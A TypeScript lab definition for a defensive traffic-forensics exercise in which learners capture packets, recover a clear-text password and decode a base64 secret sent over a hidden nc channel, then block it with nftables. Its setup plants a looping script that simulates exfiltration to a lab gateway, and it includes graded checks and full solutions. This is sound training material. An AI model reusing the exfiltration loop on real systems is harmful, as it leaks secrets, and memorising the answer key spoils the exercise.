import { localized as t } from '../../i18n/locale';
import type { LabDefinition, LabMission } from '../types';
import type { Random } from '../variation';
import { hex, ipPattern, put } from './helpers';

interface Values { gateway: string; host: string; port: number; user: string; password: string; secret: string }

const defaults: Values = { gateway: '10.0.70.1', host: '10.0.70.20', port: 7331, user: 'finance', password: 'Winter-4821', secret: 'card=4556-7375-8689-9855' };
const randomValues = (random: Random): Values => ({
  gateway: '10.0.70.1',
  host: `10.0.70.${random.int(10, 99)}`,
  port: random.int(4000, 7999),
  user: random.pick(['finance', 'hr', 'legal', 'sales']),
  password: `${random.pick(['Winter', 'Summer', 'Autumn', 'Spring'])}-${random.int(1000, 9999)}`,
  secret: `token=${hex(random, 20)}`,
});

function build(v: Values): { nodes: LabDefinition['nodes']; missions: LabMission[] } {
  return {
    nodes: [
      {
        name: 'gateway', role: t('Gateway onde você investiga', 'Gateway you investigate from'), ramMb: 128,
        interfaces: [{ network: 'office', address: `${v.gateway}/24` }],
        setup: [
          'mkdir -p /run/nginx /srv/www',
          "echo ok > /srv/www/index.html",
          "printf 'server {\\n  listen 80;\\n  root /srv/www;\\n}\\n' > /etc/nginx/http.d/default.conf && nginx",
          `setsid nc -lk -p ${v.port} -e /bin/true </dev/null >/dev/null 2>&1 &`,
        ],
      },
      {
        name: 'host', role: t('Estação suspeita (não mexa nela)', 'Suspicious workstation (leave it alone)'), ramMb: 128,
        interfaces: [{ network: 'office', address: `${v.host}/24` }],
        setup: [
          put('/root/traffic.sh', [
            '#!/bin/sh',
            'while true; do',
            `  wget -q -T 2 -O /dev/null --post-data='user=${v.user}&password=${v.password}' http://${v.gateway}/index.html 2>/dev/null`,
            `  wget -q -T 2 -O /dev/null http://${v.gateway}/index.html 2>/dev/null`,
            `  echo '${v.secret}' | base64 | nc -w 2 ${v.gateway} ${v.port}`,
            '  sleep 3',
            'done',
          ].join('\n')),
          '(setsid sh /root/traffic.sh </dev/null >/dev/null 2>&1 &)',
        ],
      },
    ],
    missions: [
      {
        id: 'capture',
        title: t('Capture o tráfego', 'Capture the traffic'),
        instructions: t('No **gateway**, grave uns 20 segundos de tráfego em `/root/capture.pcap`.', 'On **gateway**, record about 20 seconds of traffic into `/root/capture.pcap`.'),
        hints: [t('`tcpdump -i eth0 -w arquivo`, interrompa com Ctrl+C.', '`tcpdump -i eth0 -w file`, stop it with Ctrl+C.')],
        checks: [{ kind: 'exec', id: 'pcap', title: t('Captura gravada', 'Capture recorded'), failure: t(`A captura precisa ter pacotes enviados por ${v.host}.`, `The capture must hold packets sent by ${v.host}.`), weight: 15, node: 'gateway', run: `tcpdump -nr /root/capture.pcap 'src host ${v.host} and tcp' 2>/dev/null | grep -q '${ipPattern(v.host)}'` }],
        solution: [{ node: 'gateway', run: 'timeout 15 tcpdump -i eth0 -U -w /root/capture.pcap 2>/dev/null; test -s /root/capture.pcap' }],
      },
      {
        id: 'credentials',
        title: t('O que passou em claro', 'What went in the clear'),
        instructions: t('Alguma senha cruzou a rede sem criptografia. Grave só a senha em `/root/password.txt`.', 'A password crossed the network unencrypted. Write only the password to `/root/password.txt`.'),
        hints: [t('`tcpdump -A -r /root/capture.pcap` mostra o conteúdo dos pacotes. Procure por requisições POST.', '`tcpdump -A -r /root/capture.pcap` shows packet contents. Look for POST requests.')],
        checks: [{ kind: 'exec', id: 'password', title: t('Credencial encontrada', 'Credential found'), failure: t('A senha registrada não é a que passou pela rede.', 'The recorded password is not the one on the wire.'), weight: 25, node: 'gateway', run: 'cat /root/password.txt', outputMatches: `^${v.password}\\s*$` }],
        solution: [{ node: 'gateway', run: "tcpdump -A -r /root/capture.pcap 2>/dev/null | grep -o 'password=[A-Za-z0-9-]*' | head -n 1 | cut -d= -f2 > /root/password.txt" }],
      },
      {
        id: 'exfil',
        title: t('O canal escondido', 'The hidden channel'),
        instructions: t('A estação também envia dados a uma porta fora do comum. Descubra o conteúdo, decodifique e grave o texto original em `/root/leak.txt`.', 'The workstation also sends data to an unusual port. Find the content, decode it and write the original text to `/root/leak.txt`.'),
        hints: [
          t('Filtre o que não é HTTP: `tcpdump -nA -r /root/capture.pcap "tcp and not port 80"`.', 'Filter out HTTP: `tcpdump -nA -r /root/capture.pcap "tcp and not port 80"`.'),
          t('O texto com cara de aleatório terminando em `=` costuma ser base64: `base64 -d`.', 'Random-looking text ending in `=` is usually base64: `base64 -d`.'),
        ],
        checks: [{ kind: 'file', id: 'leak', title: t('Vazamento decodificado', 'Leak decoded'), failure: t('/root/leak.txt não contém o dado vazado.', '/root/leak.txt does not hold the leaked data.'), weight: 30, node: 'gateway', path: '/root/leak.txt', contains: v.secret }],
        solution: [{ node: 'gateway', run: `echo '${v.secret}' | base64 > /tmp/x && tcpdump -nA -r /root/capture.pcap 'tcp dst port ${v.port}' 2>/dev/null | grep -o "$(cat /tmp/x)" | head -n 1 | base64 -d > /root/leak.txt` }],
      },
      {
        id: 'block',
        title: t('Estanque o vazamento', 'Stop the leak'),
        instructions: t('Com nftables no **gateway**, bloqueie só o canal de vazamento. A estação continua navegando por HTTP.', 'With nftables on **gateway**, block only the leak channel. The workstation keeps browsing over HTTP.'),
        hints: [t('Bloqueie pela porta de destino na cadeia `input`, não pelo IP inteiro.', 'Block by destination port on the `input` chain, not the whole IP.')],
        checks: [
          { kind: 'service', id: 'channel-closed', title: t('Canal fechado', 'Channel closed'), failure: t('A porta usada no vazamento ainda aceita conexões.', 'The port used by the leak still accepts connections.'), weight: 20, node: 'host', host: v.gateway, port: v.port, reachable: false },
          { kind: 'exec', id: 'web-kept', title: t('HTTP mantido, só o canal bloqueado', 'HTTP kept, only the channel blocked'), failure: t('O HTTP parou, ou não há regra descartando o canal.', 'HTTP stopped, or no rule drops the channel.'), weight: 10, node: 'host', run: `wget -q -T 3 -O /dev/null http://${v.gateway}/index.html && ! nc -z -w 2 ${v.gateway} ${v.port} </dev/null` },
        ],
        solution: [{ node: 'gateway', run: `nft add table inet filter && nft 'add chain inet filter input { type filter hook input priority 0; }' && nft 'add rule inet filter input tcp dport ${v.port} drop'` }],
      },
    ],
  };
}

export const pcapForensics: LabDefinition = {
  slug: 'pcap-forensics',
  version: 1,
  category: 'defensive',
  difficulty: 'intermediate',
  minutes: 40,
  driver: 'wasm',
  title: t('Análise de tráfego: o que vazou?', 'Traffic analysis: what leaked?'),
  summary: t('Uma estação está se comportando de forma estranha. Capture, leia os pacotes, ache a credencial em claro e o canal de vazamento, e bloqueie só ele.', 'A workstation is behaving oddly. Capture, read the packets, find the clear-text credential and the leak channel, and block only that.'),
  objectives: [
    t('Capturar e filtrar tráfego com tcpdump', 'Capture and filter traffic with tcpdump'),
    t('Reconhecer credenciais em claro e exfiltração codificada', 'Recognise clear-text credentials and encoded exfiltration'),
    t('Conter com o menor bloqueio possível', 'Contain with the narrowest block'),
  ],
  prerequisites: [t('TCP/IP e HTTP básicos', 'Basic TCP/IP and HTTP')],
  skills: ['blue-team-forensics', 'network-security'],
  networks: [{ id: 'office', cidr: '10.0.70.0/24' }],
  ...build(defaults),
  vary: (random) => build(randomValues(random)),
};
